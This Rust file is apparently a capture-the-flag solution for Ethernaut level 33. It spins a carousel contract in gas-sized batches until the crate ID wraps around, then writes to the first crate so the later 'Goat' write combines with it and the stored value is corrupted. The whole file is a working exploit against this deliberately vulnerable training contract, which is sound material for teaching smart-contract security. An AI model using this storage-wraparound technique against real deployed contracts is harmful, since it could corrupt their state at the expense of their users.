//! Ethernaut 33 — MagicAnimalCarousel.
//!
//! Goal: after the validation spin stores "Goat", the current crate must
//! hold something other than the plain "Goat" encoding.
//!
//! https://github.com/ethernaut/blob/d05643a/contracts/src/levels/MagicAnimalCarousel.sol

use alloy::primitives::U256;
use async_trait::async_trait;
use ctf::Actor;
use ctf::ethereum::ethernaut::lvl33_magic_animal_carousel::*;

alloy::sol!(
    #[sol(rpc)]
    CarouselHelper,
    "out/CarouselHelper.sol/CarouselHelper.json"
);

const LAST_CRATE: u32 = 65534;
const GAS_BUDGET: u64 = 29_000_000;

pub struct Exploit;

#[async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Self::Target,
        offender: &Actor,
    ) -> eyre::Result<()> {
        let provider = offender.provider();
        let carousel =
            MagicAnimalCarousel::new(target.address, provider.clone());
        let helper = CarouselHelper::deploy(provider.clone()).await?;

        // A spin always writes the crate after the current one, and that
        // crate starts empty. The one crate that is reached again is the
        // first: after the last crate, the next id wraps around to it.
        // Spin until the last crate is current, in batches that fit a block.
        let mut batch = 1000u32;
        loop {
            let current: u32 = carousel
                .currentCrateId()
                .call()
                .await?
                .try_into()
                .expect("crate id fits");
            let remaining = LAST_CRATE - current;
            if remaining == 0 {
                break;
            }
            let times = batch.min(remaining);
            let call = helper
                .spin(target.address, U256::from(times))
                .from(offender.address());
            let gas = call.estimate_gas().await?;
            if gas > GAS_BUDGET {
                batch = times / 2;
                eyre::ensure!(
                    batch > 0,
                    "a single spin exceeds the gas budget"
                );
                continue;
            }
            call.send().await?.watch().await?;
            if gas * 2 < GAS_BUDGET {
                batch = times * 2;
            }
        }

        // Give the first crate an animal, so the validation spin's write
        // combines with it instead of storing a plain "Goat".
        carousel
            .changeAnimal("Fish".into(), U256::ZERO)
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;
        Ok(())
    }
}
